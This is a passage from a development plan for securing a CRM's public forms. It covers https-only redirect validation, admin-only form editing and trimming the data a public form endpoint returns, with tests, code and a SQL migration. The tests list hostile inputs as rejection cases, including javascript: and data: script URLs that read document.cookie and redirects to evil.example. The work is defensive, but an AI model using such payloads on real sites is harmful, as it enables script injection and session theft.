- Produces: `normalizeFormRedirectUrl(value: unknown): string | null` (throws `Error("FORM_REDIRECT_URL_INVALID")`); `safeFormRedirectUrl(value: unknown): string | null` (never throws). HTTP: `FORM_REDIRECT_URL_INVALID` → 400 "The redirect address must be a full https:// address."

- [ ] **Step 1: Write the failing tests**

Create `tests/form-redirect-url.test.ts`:

```ts
import { describe, expect, it } from "vitest";
import { normalizeFormRedirectUrl, safeFormRedirectUrl } from "@/lib/forms/redirect-url";

describe("form redirect address (SEC-2)", () => {
  it.each([
    "javascript:alert(document.cookie)",
    "  JavaScript:alert(1)",
    "data:text/html,<script>alert(1)</script>",
    "vbscript:msgbox(1)",
    "http://example.com/thanks",
    "//evil.example/x",
    "/dashboard/users",
    "https://user:pass@example.com/",
    "https://",
  ])("refuses %j", (value) => {
    expect(() => normalizeFormRedirectUrl(value)).toThrow("FORM_REDIRECT_URL_INVALID");
    expect(safeFormRedirectUrl(value)).toBeNull();
  });

  it("refuses a non-string", () => {
    expect(() => normalizeFormRedirectUrl(42)).toThrow("FORM_REDIRECT_URL_INVALID");
  });

  it("treats empty as no redirect", () => {
    for (const value of [undefined, null, "", "   "]) expect(normalizeFormRedirectUrl(value)).toBeNull();
  });

  it("accepts and normalises an https address", () => {
    expect(normalizeFormRedirectUrl("  https://Apply.Example.edu/thanks?x=1 ")).toBe("https://apply.example.edu/thanks?x=1");
    expect(safeFormRedirectUrl("https://apply.example.edu/thanks")).toBe("https://apply.example.edu/thanks");
  });
});
```

Append to `tests/forms-postgres.test.ts` (inside the top-level `describe`, after the `entitlement gating` block):

```ts
  describe("form redirect address (SEC-2)", () => {
    const admin = { id: "admin-1", tenantId: "tenant-1", isPlatformAdmin: true };
    const ROW = {
      id: "form-1", tenantId: "tenant-1", name: "Admissions", description: null, fields: [{ id: "f1", label: "Name" }], config: {},
      isActive: true, submitButtonText: "Submit", successMessage: "Thanks", redirectUrl: null, spamProtection: true, rateLimit: 10,
      duplicateAction: "CREATE", theme: "default", createdAt: "2026-01-01T00:00:00.000Z", updatedAt: "2026-01-01T00:00:00.000Z",
      deletedAt: null, draft: null, publishedVersion: 1, createdBy: "admin-1",
    };
    const formUpdates = () => queryOneMock.mock.calls.filter((call) => String(call[0]).startsWith('update "Form"'));

    beforeEach(() => {
      queryMock.mockResolvedValue([]);
      executeMock.mockResolvedValue(1);
    });

    it("refuses a javascript: redirect on save and changes nothing", async () => {
      queryOneMock.mockImplementation(async (sql: string) => (String(sql).includes('"Form"') ? ROW : null));
      const { updateFormForTenant } = await import("@/lib/repositories/forms-postgres");
      await expect(updateFormForTenant(admin, "form-1", { config: { redirectUrl: "javascript:alert(document.cookie)" } })).rejects.toThrow("FORM_REDIRECT_URL_INVALID");
      expect(formUpdates()).toHaveLength(0);
    });

    it("stores an https redirect in both the column and the config", async () => {
      queryOneMock.mockImplementation(async (sql: string) => (String(sql).includes('"Form"') ? ROW : null));
      const { updateFormForTenant } = await import("@/lib/repositories/forms-postgres");
      await updateFormForTenant(admin, "form-1", { config: { redirectUrl: " https://apply.example.edu/thanks " } });
      const update = formUpdates()[0];
      expect(update[1]).toContain("https://apply.example.edu/thanks");
      expect(update[1].some((value: unknown) => typeof value === "string" && value.includes('"redirectUrl":"https://apply.example.edu/thanks"'))).toBe(true);
    });

    it("refuses to publish a draft whose redirect isn't https", async () => {
      queryOneMock.mockImplementation(async (sql: string) =>
        String(sql).includes("for update") ? { ...ROW, draft: { fields: [{ id: "f1", label: "Name" }], config: { redirectUrl: "http://evil.example" } } } : null,
      );
      const { publishFormForTenant } = await import("@/lib/repositories/forms-postgres");
      await expect(publishFormForTenant(admin, "form-1")).rejects.toThrow("FORM_REDIRECT_URL_INVALID");
      expect(formUpdates()).toHaveLength(0);
    });
  });
```

- [ ] **Step 2: Run them, expected failure**
  `npx vitest run tests/form-redirect-url.test.ts tests/forms-postgres.test.ts -t "redirect"`
  Expected: module not found for `@/lib/forms/redirect-url`; in forms-postgres the javascript: save resolves (no throw) and publish succeeds.

- [ ] **Step 3: Implementation**

(a) Create `src/lib/forms/redirect-url.ts`:

```ts
// Where a public form sends the visitor after submitting (SEC-2). Public forms are served from the
// CRM's own origin, so anything but a plain https:// address (javascript:, data:, a relative path)
// would run in, or navigate within, the signed-in CRM. Used by the server when a redirect is saved
// or published, and again by the public renderer before it navigates.
export function normalizeFormRedirectUrl(value: unknown): string | null {
  if (value === undefined || value === null) return null;
  if (typeof value !== "string") throw new Error("FORM_REDIRECT_URL_INVALID");
  const trimmed = value.trim();
  if (!trimmed) return null;
  let url: URL;
  try {
    url = new URL(trimmed);
  } catch {
    throw new Error("FORM_REDIRECT_URL_INVALID");
  }
  if (url.protocol !== "https:" || !url.hostname || url.username || url.password) throw new Error("FORM_REDIRECT_URL_INVALID");
  return url.toString();
}

export function safeFormRedirectUrl(value: unknown): string | null {
  try {
    return normalizeFormRedirectUrl(value);
  } catch {
    return null;
  }
}
```

(b) `src/lib/repositories/forms-postgres.ts`:
- import: `import { normalizeFormRedirectUrl } from "@/lib/forms/redirect-url";`
- line 334: `if (config.redirectUrl !== undefined) updatePayload.redirectUrl = config.redirectUrl;` →
  ```ts
  if (config.redirectUrl !== undefined) updatePayload.redirectUrl = normalizeFormRedirectUrl(config.redirectUrl);
  ```
  (runs before the transaction, so an invalid address writes nothing.)
- in the `if (hasConfig) {` block (lines 356-360), right after `const { fields: _ignoredFields, ...formConfig } = config;` add:
  ```ts
      // The config copy is what the public form reads (formatFormRecord spreads it over the column).
      if ("redirectUrl" in formConfig) formConfig.redirectUrl = updatePayload.redirectUrl ?? null;
  ```
- in `publishFormForTenant`, directly after line 442 (`const content = current.draft ? … ;`) add:
  ```ts
    // SEC-2: a draft may hold a half-typed address; what goes live must be https.
    if ("redirectUrl" in content.config) content.config = { ...content.config, redirectUrl: normalizeFormRedirectUrl(content.config.redirectUrl) };
  ```
  (`content` is declared with `const`; `content.config` is a property, so reassigning it is fine.)

(c) `src/components/forms/public-form-renderer.tsx` — import `import { safeFormRedirectUrl } from "@/lib/forms/redirect-url";` and replace lines 246-250:

```tsx
            const redirectTo = safeFormRedirectUrl(config.redirectUrl);
            if (redirectTo) {
                setTimeout(() => {
                    window.location.assign(redirectTo);
                }, 2000);
            }
```

(d) `src/components/forms/form-editor.tsx` — import `safeFormRedirectUrl` and, inside the Redirect URL block (after the `<Input … />` ending line 1355), add:

```tsx
                                    {settings.redirectUrl && !safeFormRedirectUrl(settings.redirectUrl) && (
                                        <p className="text-xs text-destructive">Use a full address starting with https:// — the form can't be published with this one.</p>
                                    )}
```

(e) `src/lib/server/http.ts` — after the `ITEM_OWNER_OR_ADMIN` line (210) in `serverError`:

```ts
  // Forms (SEC-2): a redirect must be an https:// address.
  if (error instanceof Error && error.message === "FORM_REDIRECT_URL_INVALID") return NextResponse.json({ message: "The redirect address must be a full https:// address." }, { status: 400 });
```

(f) Create `migrations/0153_form_redirect_https.sql`:

```sql
-- SEC-2 (plan A2-7): a public form's redirect must be an https:// address -- forms are served from
-- the CRM's own origin, so a javascript:/data: redirect ran script in the visitor's signed-in
-- session. Blank every other value wherever a redirect is kept: the column, the live config (which
-- the public form reads), unpublished drafts and the published-version history. A blanked form
-- shows its success message instead of redirecting.

update "Form"
set "redirectUrl" = null
where "redirectUrl" is not null and btrim("redirectUrl") <> '' and "redirectUrl" !~* '^\s*https://[^/\s@]+';

update "Form"
set config = jsonb_set(config, '{redirectUrl}', 'null'::jsonb)
where jsonb_typeof(config -> 'redirectUrl') = 'string'
  and btrim(config ->> 'redirectUrl') <> ''
  and (config ->> 'redirectUrl') !~* '^\s*https://[^/\s@]+';

update "Form"
set draft = jsonb_set(draft, '{config,redirectUrl}', 'null'::jsonb)
where jsonb_typeof(draft -> 'config' -> 'redirectUrl') = 'string'
  and btrim(draft -> 'config' ->> 'redirectUrl') <> ''
  and (draft -> 'config' ->> 'redirectUrl') !~* '^\s*https://[^/\s@]+';

update "FormVersion"
set config = jsonb_set(config, '{redirectUrl}', 'null'::jsonb)
where jsonb_typeof(config -> 'redirectUrl') = 'string'
  and btrim(config ->> 'redirectUrl') <> ''
  and (config ->> 'redirectUrl') !~* '^\s*https://[^/\s@]+';
```
(The regex is deliberately simple; anything it lets through is still rejected by `safeFormRedirectUrl` in the renderer and by `normalizeFormRedirectUrl` at the next save.)

- [ ] **Step 4: Run tests, expected pass**
  `npx vitest run tests/form-redirect-url.test.ts tests/forms-postgres.test.ts` → all pass.

- [ ] **Step 5: Verify**
  - `npm run db:migrate:local` → applies `0153_form_redirect_https.sql` with no error; run it twice → second run reports nothing to apply.
  - `psql "$DATABASE_URL" -c "select count(*) from \"Form\" where \"redirectUrl\" ~* '^\s*javascript:'"` → `0`.
  - `npx tsc --noEmit -p .`, `npm run lint:crm` → clean. `npx tsx scripts/form-save-smoke.ts` → passes.
  - Manual: in the builder type `javascript:alert(1)` as Redirect URL → red hint; Publish → toast "The redirect address must be a full https:// address."

What existing workspaces will notice: forms whose redirect was not `https://…` (including plain `http://`) stop redirecting and show their success message; the builder shows why. See Decision 3 for `http://` and domain allow-lists.

---

### Task A2-8: Only workspace admins may create or change a form  (fixes: SEC-2 — edit permission)

> **Amended after owner decision 2:** admins only — creating, editing, draft saves, publishing, discarding, version restore, archive, restore and delete are for workspace admins (and platform admins); the creator and "Forms = Full" no longer qualify; everyone else keeps read access.

**Why:** Any signed-in user, partners included, can rewrite any form — including the institution's live admissions form (its redirect, `duplicateAction`, limits, CSS) — and can create new public forms. Archive/restore/delete today require creator-or-admin (`assertCreatorOrAdmin`, `forms-postgres.ts:22-27`). The owner chose the strictest rule: **every form write is for workspace admins only**, creation included, with the same meaning as `requireTenantAdmin` (`src/lib/server/auth.ts:293-301`: `isTenantAdmin || isPlatformAdmin`; after A1-2, `isTenantAdmin` means Admin & Settings = Full on a non-partner role). Being the form's creator, or having Forms at Full, no longer grants anything. Reading stays as it is for everyone who has the Forms module: the list, opening a form, its submissions and analytics, version history, contextual fills (A2-6) and the public form.

The check lives in the repository (one choke point that also covers the `crm.ts` wrappers and the smoke scripts) and in a pure helper the screens share, so the Forms screens hide the create/edit controls from non-admins instead of letting them fail on save. The routes keep `requireCurrentUser` (the read routes share the files) and map the new error to 403 through `serverError`.

**Files** (line ranges read 2026-12-03):
- Create `src/lib/forms/form-permissions.ts` (pure, no server imports; used by server and client).
- Modify `src/lib/repositories/forms-postgres.ts`:
  - `TenantUser` type (lines 14-18);
  - replace `assertCreatorOrAdmin` (lines 22-27) with `assertFormAdmin`;
  - `createFormForTenant` (lines 267-268), `updateFormForTenant` (lines 321-322), `saveFormDraftForTenant` (lines 408-409), `discardFormDraftForTenant` (lines 423-424), `publishFormForTenant` (lines 436-437), `restoreFormVersionAsDraftForTenant` (lines 477-478): one guard line after the `assertFeatureEnabled` line;
  - `archiveFormForTenant` (lines 484-488), `restoreFormForTenant` (lines 498-502), `deleteFormForTenant` (lines 513-517): guard first, `assertCreatorOrAdmin(...)` call removed.
- Modify `src/lib/server/http.ts` (`serverError`, line 210 area, next to the A2-7 line). `ITEM_OWNER_OR_ADMIN` stays: automations still use it (`automations-postgres.ts:21-23`).
- Modify `src/app/dashboard/forms/page.tsx`: `canManage` (lines 47-50), "New form" header button (line 189), row menu (lines 220-237), empty state (lines 261-266).
- Modify `src/app/dashboard/forms/[formId]/page.tsx`: imports (lines 1-21), `TABS` (lines 23-29), component start (lines 33-40), loading branch (line 72), archived banner (lines 112-117), tabs and panels (lines 118-131).
- Modify `scripts/archive-owner-smoke.ts`: header (lines 1-10), import (line 15), form part (lines 48-54). It currently has a non-admin create, archive and restore a form, which this task forbids.
- Test: create `tests/form-permissions.test.ts`; append to `tests/forms-postgres.test.ts`.

Routes covered (all read 2026-12-03; each ends in `serverError` directly or via `formRouteError`, `src/lib/server/form-route-errors.ts:5-15`): `POST /api/forms` (`route.ts:18-34`), `PATCH`/`DELETE /api/forms/[id]` (`[id]/route.ts:23-71`, draft autosave included), `DELETE /api/forms/[id]/draft`, `POST /api/forms/[id]/publish`, `POST /api/forms/[id]/restore`, `POST /api/forms/[id]/versions/[version]/restore`. Read routes unchanged: `GET /api/forms`, `GET /api/forms/[id]`, `GET …/versions`, `…/stats`, `…/submissions`, `/api/forms/available`.

UI read 2026-12-03: `src/components/forms/form-editor.tsx` (autosave at lines 496-560 PATCHes as soon as anything changes; Publish/Discard at lines 791-793) and `crm-placement-editor.tsx` (PATCH at lines 236-237) are write-only surfaces, so non-admins don't get them mounted at all. `contextual-forms-panel.tsx` only fills forms (A2-6) and has no edit controls. Other links to `/dashboard/forms` (`NavigationDrawer.tsx:142`, `module-health.ts:82` "Create a form") land on the list page, which handles non-admins below.

**Interfaces:**
- Produces: `canManageForms(user): boolean` from `@/lib/forms/form-permissions`; internal `assertFormAdmin(user)`; error `FORM_ADMIN_ONLY` → HTTP 403 "Only a workspace admin can create or change forms."
- Consumes: `isTenantAdmin` / `isPlatformAdmin` on the request user (A1-2 gives `isTenantAdmin` its meaning) and on `useAuth().user` (already read by `role-guard.tsx:51` and `forms/page.tsx:50`).

- [ ] **Step 1: Write the failing tests**

Create `tests/form-permissions.test.ts`:

```ts
import { describe, expect, it } from "vitest";
import { canManageForms } from "@/lib/forms/form-permissions";

describe("canManageForms (owner decision 2: admins only)", () => {
  it("is true for a workspace admin and a platform admin", () => {
    expect(canManageForms({ isTenantAdmin: true })).toBe(true);
    expect(canManageForms({ isPlatformAdmin: true })).toBe(true);
  });

  it("is false for everyone else, partners included", () => {
    expect(canManageForms(null)).toBe(false);
    expect(canManageForms(undefined)).toBe(false);
    expect(canManageForms({})).toBe(false);
    expect(canManageForms({ isTenantAdmin: false })).toBe(false);
    expect(canManageForms({ isTenantAdmin: true, isPartner: true })).toBe(false);
  });
});
```

Append to `tests/forms-postgres.test.ts` (inside the top-level `describe`; its outer `beforeEach` resets the three mocks before each test):

```ts
  describe("only workspace admins change forms (SEC-2, owner decision 2)", () => {
    const ROW = {
      id: "form-1", tenantId: "tenant-1", name: "Admissions", description: null, fields: [{ id: "f1", label: "Name" }], config: {},
      isActive: true, submitButtonText: "Submit", successMessage: "Thanks", redirectUrl: null, spamProtection: true, rateLimit: 10,
      duplicateAction: "CREATE", theme: "default", createdAt: "2026-01-01T00:00:00.000Z", updatedAt: "2026-01-01T00:00:00.000Z",
      deletedAt: null, draft: { fields: [{ id: "f1", label: "Full name" }], config: {} }, publishedVersion: 1, createdBy: "creator-1",
    };
    const formTouches = () =>
      [...queryOneMock.mock.calls, ...queryMock.mock.calls, ...executeMock.mock.calls]
        .filter((call) => /(from|update|into) "Form(Version)?"/.test(String(call[0])));
    const person = (id: string, extra: Record<string, unknown> = {}) => ({ id, tenantId: "tenant-1", role: { permissions: { modules: {} } }, ...extra });

    beforeEach(() => {
      queryOneMock.mockImplementation(async (sql: string) => {
        const text = String(sql);
        if (text.includes('"ObjectDefinition"')) return { id: "object-lead" };
        if (text.includes('"Form"')) return ROW;
        return null;
      });
      queryMock.mockResolvedValue([]);
      executeMock.mockResolvedValue(1);
    });

    it.each([
      ["the form's creator", person("creator-1")],
      ["a role with Forms at Full", person("head-1", { role: { permissions: { modules: { forms: "full" } } } })],
      ["a role with All records that isn't an admin", person("mgr-1", { role: { permissions: { recordAccess: "ALL" } } })],
      ["a partner", person("partner-1", { isPartner: true })],
      ["a partner wrongly flagged as admin", person("partner-2", { isPartner: true, isTenantAdmin: true })],
    ])("refuses %s on every write, before reading or writing the form", async (_label, user) => {
      const repo = await import("@/lib/repositories/forms-postgres");
      const writes: Array<() => Promise<unknown>> = [
        () => repo.createFormForTenant(user, { name: "New form" }),
        () => repo.updateFormForTenant(user, "form-1", { config: { duplicateAction: "UPDATE" } }),
        () => repo.saveFormDraftForTenant(user, "form-1", { fields: [] }),
        () => repo.discardFormDraftForTenant(user, "form-1"),
        () => repo.publishFormForTenant(user, "form-1"),
        () => repo.restoreFormVersionAsDraftForTenant(user, "form-1", 1),
        () => repo.archiveFormForTenant(user, "form-1"),
        () => repo.restoreFormForTenant(user, "form-1"),
        () => repo.deleteFormForTenant(user, "form-1"),
      ];
      for (const write of writes) await expect(write()).rejects.toThrow("FORM_ADMIN_ONLY");
      expect(formTouches()).toHaveLength(0);
    });

    it("still lets a non-admin open a form", async () => {
      const { getFormForTenant } = await import("@/lib/repositories/forms-postgres");
      await expect(getFormForTenant(person("rep-1"), "form-1")).resolves.toMatchObject({ id: "form-1" });
    });

    it("allows a workspace admin and a platform admin", async () => {
      const repo = await import("@/lib/repositories/forms-postgres");
      const admin = person("admin-9", { isTenantAdmin: true });
      await expect(repo.createFormForTenant(admin, { name: "New form" })).resolves.toMatchObject({ id: "form-1" });
      await expect(repo.updateFormForTenant(admin, "form-1", { name: "A" })).resolves.toBeDefined();
      await expect(repo.archiveFormForTenant(admin, "form-1")).resolves.toBeDefined();
      await expect(repo.updateFormForTenant(person("ops-1", { isPlatformAdmin: true }), "form-1", { name: "B" })).resolves.toBeDefined();
    });
  });
```

- [ ] **Step 2: Run them, expected failure**
  `npx vitest run tests/form-permissions.test.ts tests/forms-postgres.test.ts -t "admin"`
  Expected: FAIL — `form-permissions.test.ts` can't resolve `@/lib/forms/form-permissions`; in `forms-postgres.test.ts` the creator, Forms-Full, All-records and partner calls resolve instead of rejecting (archive/restore/delete reject with `ITEM_OWNER_OR_ADMIN`, not `FORM_ADMIN_ONLY`), and `formTouches()` is not empty. The two existing "entitlement gating" tests still pass (the guard runs after `assertFeatureEnabled`, so a non-admin on a disabled workspace still gets `FEATURE_DISABLED`).

- [ ] **Step 3: Implementation**

(a) Create `src/lib/forms/form-permissions.ts`:

```ts
// Owner decision 2 (2026-12-03): creating, changing, saving drafts of, publishing, discarding,
// archiving, restoring and deleting forms is for workspace admins and platform admins only — the
// same people requireTenantAdmin lets through. "Workspace admin" is A1-2's meaning (Admin &
// Settings = Full on a non-partner role). Being the creator, or having Forms at Full, doesn't
// count. Everyone else with the Forms module can still read: the list, a form, its submissions
// and analytics, and fill contextual forms. No server imports: the Forms screens use it too.
export type FormPermissionUser = {
  isTenantAdmin?: boolean | null;
  isPlatformAdmin?: boolean | null;
  isPartner?: boolean | null;
} | null | undefined;

export function canManageForms(user: FormPermissionUser): boolean {
  if (!user) return false;
  if (user.isPlatformAdmin === true) return true;
  return user.isTenantAdmin === true && user.isPartner !== true;
}
```

(b) `src/lib/repositories/forms-postgres.ts`:

- import, with the other imports: `import { canManageForms } from "@/lib/forms/form-permissions";`
- `TenantUser` (lines 14-18) →
  ```ts
  type TenantUser = {
    id: string;
    tenantId: string | null;
    isPlatformAdmin?: boolean;
    isTenantAdmin?: boolean;
    isPartner?: boolean;
  };
  ```
- replace lines 22-27 (the comment and `assertCreatorOrAdmin`) with:
  ```ts
  // Every form write is admin-only (owner decision 2, 2026-12-03; SEC-2). Runs before the form is
  // read, so a non-admin learns nothing about it. Reads are not gated here.
  function assertFormAdmin(user: TenantUser) {
    if (!canManageForms(user)) throw new Error("FORM_ADMIN_ONLY");
  }
  ```
- `createFormForTenant`, `updateFormForTenant`, `saveFormDraftForTenant`, `discardFormDraftForTenant`, `publishFormForTenant`, `restoreFormVersionAsDraftForTenant`: directly after each function's `await assertFeatureEnabled(user.tenantId, "formBuilderEnabled", { isPlatformAdmin: user.isPlatformAdmin });` line add
  ```ts
  assertFormAdmin(user);
  ```
  (`restoreFormVersionAsDraftForTenant` checks before it reads the `FormVersion` snapshot; its call into `saveFormDraftForTenant` checks again, harmlessly.)
- `archiveFormForTenant` (line 484), `restoreFormForTenant` (line 498), `deleteFormForTenant` (line 513): make `assertFormAdmin(user);` the first line of each body, and delete the `assertCreatorOrAdmin(user, ….createdBy);` line in each (lines 488, 502, 517). The `select "createdBy"` / `select id, "deletedAt", "createdBy"` reads stay as the existence checks (`FORM_NOT_FOUND`, `FORM_NOT_ARCHIVED`).
- `/usr/bin/grep -n "assertCreatorOrAdmin" src/lib/repositories/forms-postgres.ts` → no matches.

(c) `src/lib/server/http.ts` — in `serverError`, next to the A2-7 `FORM_REDIRECT_URL_INVALID` line:
```ts
  // Forms: every create/change is admin-only (owner decision 2).
  if (error instanceof Error && error.message === "FORM_ADMIN_ONLY") return NextResponse.json({ message: "Only a workspace admin can create or change forms." }, { status: 403 });
```

(d) `src/app/dashboard/forms/page.tsx` (the list):

- import: `import { canManageForms } from "@/lib/forms/form-permissions";`
- lines 49-50 →
  ```tsx
      // Creating, changing, archiving, restoring and deleting forms: workspace admins only (owner
      // decision 2). Everyone else can open a form to see its submissions and analytics.
      const isAdmin = canManageForms(user as any);
  ```
- every `canManage(form)` (lines 224, 235, 236) → `isAdmin`.
- line 228, the disabled item → `</> : <DropdownMenuItem disabled>Only an admin can restore it</DropdownMenuItem>}`
- line 232, the first live-row item →
  ```tsx
  <DropdownMenuItem asChild><Link href={`/dashboard/forms/${form.id}`}><Pencil className="size-4" />{isAdmin ? "Open in editor" : "Open"}</Link></DropdownMenuItem>
  ```
- line 189 →
  ```tsx
                  primaryAction={isAdmin ? <Button onClick={() => { setNameError(null); setCreateOpen(true); }}><Plus className="size-4" />New form</Button> : undefined}
  ```
- lines 261-266 (the "No forms yet" empty state) →
  ```tsx
                  } : {
                      icon: <FileText />,
                      title: "No forms yet",
                      description: isAdmin ? "Create a form to collect leads from your website or a campaign." : "A workspace admin can create forms to collect leads from your website or a campaign.",
                      action: isAdmin ? <Button onClick={() => { setNameError(null); setCreateOpen(true); }}><Plus className="size-4" />New form</Button> : undefined,
                  }}
  ```
  The `StandardDialog` for "New form" stays; non-admins can't open it.

(e) `src/app/dashboard/forms/[formId]/page.tsx` (one form):

- imports: add `import { useAuth } from '@/providers/auth-provider';` and `import { canManageForms } from '@/lib/forms/form-permissions';`
- after `type BuilderTab = …` (line 29) add
  ```tsx
  // Non-admins see a form's results only (owner decision 2): the builder and placement panels
  // save as soon as anything changes, so they aren't mounted for them at all.
  const READ_ONLY_TABS = TABS.filter((tab) => tab.value === 'submissions' || tab.value === 'analytics');
  ```
- line 34, start of the component body, add
  ```tsx
      const { user, isLoading: authLoading } = useAuth();
      const isAdmin = canManageForms(user as any);
      const tabs = (isAdmin ? TABS : READ_ONLY_TABS) as unknown as PageTab<BuilderTab>[];
  ```
- line 40 →
  ```tsx
      const [activeTab, setActiveTab] = usePageTab<BuilderTab>(tabs, isAdmin ? 'editor' : 'submissions');
  ```
- line 72, the loading branch: `if ((loading && !form) || authLoading) {` (so a `?tab=editor` link doesn't flash the read-only tabs while the profile loads).
- line 115, in the archived banner (lines 112-117): the `Restore` button becomes `{isAdmin ? <Button size="sm" variant="outline" onClick={restoreArchived}>Restore</Button> : null}`.
- after the archived banner add
  ```tsx
              {!isAdmin && !form.deletedAt ? (
                  <p role="status" className="mb-3 rounded-lg bg-muted px-3 py-2 text-sm text-muted-foreground">
                      Only a workspace admin can change this form. You can see its submissions and analytics here.
                  </p>
              ) : null}
  ```
- line 118: `<PageTabs label="Form" tabs={tabs} value={activeTab} onChange={setActiveTab} className="mb-3" />`
- lines 123-125 and 128-130: wrap each of the two panels in `{isAdmin ? ( … ) : null}`:
  ```tsx
                  {isAdmin ? (
                      <div hidden={activeTab !== 'editor'} className="min-h-[calc(100vh-240px)]">
                          <FormEditor initialForm={form} onSaved={setForm} />
                      </div>
                  ) : null}
                  {activeTab === 'submissions' ? <div className="p-3 md:p-4"><SubmissionsTable formId={formId} /></div> : null}
                  {activeTab === 'analytics' ? <div className="p-3 md:p-4"><AnalyticsDashboard formId={formId} /></div> : null}
                  {isAdmin ? (
                      <div hidden={activeTab !== 'placement'}>
                          <CrmPlacementEditor initialForm={form} onSaved={setForm} />
                      </div>
                  ) : null}
  ```
  "Copy public link" and "Open public form" stay for everyone.

(f) `scripts/archive-owner-smoke.ts`:

- header lines 2-7 →
  ```ts
   * Local-only real-database check of who may archive, restore or delete for good:
   *   - forms (owner decision 2, 2026-12-03): workspace admins only, creation and edits included;
   *     the recorded creator gets nothing extra;
   *   - automations (decided 2026-10-03): the creator or an admin; an automation with no
   *     recorded creator (made before this was tracked) is admin-only.
  ```
- line 15 → `import { archiveFormForTenant, createFormForTenant, restoreFormForTenant, updateFormForTenant } from "../src/lib/repositories/forms-postgres";`
- lines 48-54 →
  ```ts
      await rejects(() => createFormForTenant(creator, { name: "Rep's form" }), "FORM_ADMIN_ONLY", "a non-admin can't create a form");
      const form: any = await createFormForTenant(admin, { name: "Admin's form" });
      check(form.createdBy === admin.id, "a new form records its creator");
      await q(`update "Form" set "createdBy" = $2 where id = $1`, [form.id, creator.id]);
      await rejects(() => updateFormForTenant(creator, form.id, { name: "Renamed" }), "FORM_ADMIN_ONLY", "even its recorded creator can't change a form");
      await rejects(() => archiveFormForTenant(creator, form.id), "FORM_ADMIN_ONLY", "or archive it");
      await archiveFormForTenant(admin, form.id);
      await rejects(() => restoreFormForTenant(colleague, form.id), "FORM_ADMIN_ONLY", "a non-admin can't restore it");
      await restoreFormForTenant(admin, form.id);
      check((await q(`select "deletedAt" from "Form" where id = $1`, [form.id])).rows[0].deletedAt === null, "an admin can archive and restore it");
  ```
  The automation part (lines 56-69) is unchanged (A3's owner decision 3 amendment, if it changes automation archive rules, updates it).

- [ ] **Step 4: Run tests, expected pass**
  `npx vitest run tests/form-permissions.test.ts tests/forms-postgres.test.ts` → all pass (the existing "platform admin bypass" test passes through the platform-admin branch; the "entitlement gating" tests still see `FEATURE_DISABLED` first).

- [ ] **Step 5: Verify**
  - `npx tsc --noEmit -p .` → no errors (callers pass the full request user, which has `isTenantAdmin`/`isPlatformAdmin`/`isPartner`).
  - `npx tsx scripts/archive-owner-smoke.ts` → passes with the new form checks.
  - `npx tsx scripts/form-save-smoke.ts`, `npx tsx scripts/form-drafts-smoke.ts`, `npx tsx scripts/archive-smoke.ts` and `npx tsx scripts/form-submit-side-effects-smoke.ts` → pass unchanged (their users are platform admins or `isTenantAdmin: true`; the `outsider` users are admins of another workspace, so they still get `FORM_NOT_FOUND`).
  - `npm run lint:crm` → clean.
  - `/usr/bin/grep -rn -E "(create|update|publish|delete|archive|restore)Form(Draft|Version)?(AsDraft)?ForTenant|discardFormDraftForTenant|saveFormDraftForTenant" src scripts` → only the routes listed above, the `crm.ts` wrappers and the smoke scripts; none call them as a synthetic or system user.
  - In the browser (local): as a rep with the Forms module, Forms shows no "New form" button, the row menu says "Open" with no Archive, and a form opens on Submissions with only Submissions and Analytics tabs plus the "Only a workspace admin…" note; `curl -X PATCH /api/forms/<id>` with the rep's cookie → 403 with that message. As an admin, everything is as before.

What existing workspaces will notice: only workspace admins (Admin & Settings = Full) can create, edit, publish, switch on/off, archive, restore or delete forms. Reps who built their own forms keep seeing them, their submissions and analytics, but can't change them; an admin must. Admissions heads who need to manage forms need Admin & Settings = Full (or an admin does it for them). Tell launch customers before deploy group 2.

---
### Task A2-9: The public form endpoint returns only what a visitor's page needs  (fixes: SEC-13 — data exposure)

**Why:** `GET /api/public/forms/[identifier]` returns the whole formatted row: the unpublished `draft` (unreleased questions), `createdBy`, `publishedVersion`, placements, visible user/team ids, rate limit, duplicate mode. Return a fixed public shape instead. Consumers checked: `public-form-page.tsx` (uses `slug`, `isActive`, `name`, `description`, `config`), `public-form-renderer.tsx` (config keys `fields, tabs, sections, useMultiStep, showSectionNames, layoutColumns, submitButtonText, successMessage, redirectUrl, theme, customCss`), and `contextual-forms-panel.tsx:262` (`name`, `description`, `config.fields/sections/tabs/submitButtonText`).

**Files:**
- Modify `src/lib/repositories/forms-postgres.ts:541-552` (`getPublicForm`) and add `publicFormView` just above it.
- Test: append to `tests/forms-postgres.test.ts`.

**Interfaces:**
- Produces: `getPublicForm(identifier): Promise<PublicFormView | null>` where `PublicFormView = { id; slug; name; description; isActive; config: { fields; tabs?; sections?; useMultiStep?; showSectionNames?; layoutColumns?; submitButtonText; successMessage; redirectUrl: string | null; theme; customCss } }`.

- [ ] **Step 1: Write the failing test** — append inside the top-level `describe` of `tests/forms-postgres.test.ts`:

```ts
  it("public form endpoint returns only the published public shape (SEC-13)", async () => {
    queryOneMock.mockImplementation(async (sql: string) =>
      String(sql).includes('from "Form" where id')
        ? {
            id: "form-1", tenantId: "tenant-1", name: "Admissions", description: "Apply now",
            fields: [{ id: "f1", label: "Name", mapping: "lead.name" }],
            config: { placements: ["LEAD_DETAIL"], visibleUserIds: ["user-secret-3"], customCss: ".x{}", redirectUrl: "javascript:alert(1)", tabs: [{ id: "t1", label: "One" }] },
            isActive: true, submitButtonText: "Apply", successMessage: "Thanks", redirectUrl: "javascript:alert(1)", spamProtection: true,
            rateLimit: 10, duplicateAction: "UPDATE", defaultOwnerId: "user-secret-2", theme: "default",
            createdAt: "2026-01-01T00:00:00.000Z", updatedAt: "2026-01-01T00:00:00.000Z", deletedAt: null,
            draft: { fields: [{ id: "f9", label: "Unreleased scholarship question" }], config: {} }, publishedVersion: 3, createdBy: "user-secret-1",
          }
        : null,
    );
    queryMock.mockResolvedValue([]);
    const { getPublicForm } = await import("@/lib/repositories/forms-postgres");
    const view: any = await getPublicForm("form-1");

    expect(Object.keys(view).sort()).toEqual(["config", "description", "id", "isActive", "name", "slug"]);
    const text = JSON.stringify(view);
    expect(text).not.toMatch(/Unreleased|user-secret|placements|visibleUserIds|rateLimit|duplicateAction|spamProtection|publishedVersion|createdBy|defaultOwnerId/);
    expect(view.config.fields).toEqual([{ id: "f1", label: "Name", mapping: "lead.name" }]);
    expect(view.config.tabs).toEqual([{ id: "t1", label: "One" }]);
    expect(view.config.customCss).toBe(".x{}");
    expect(view.config.submitButtonText).toBe("Apply");
    expect(view.config.redirectUrl).toBeNull();
  });
```

- [ ] **Step 2: Run it, expected failure**
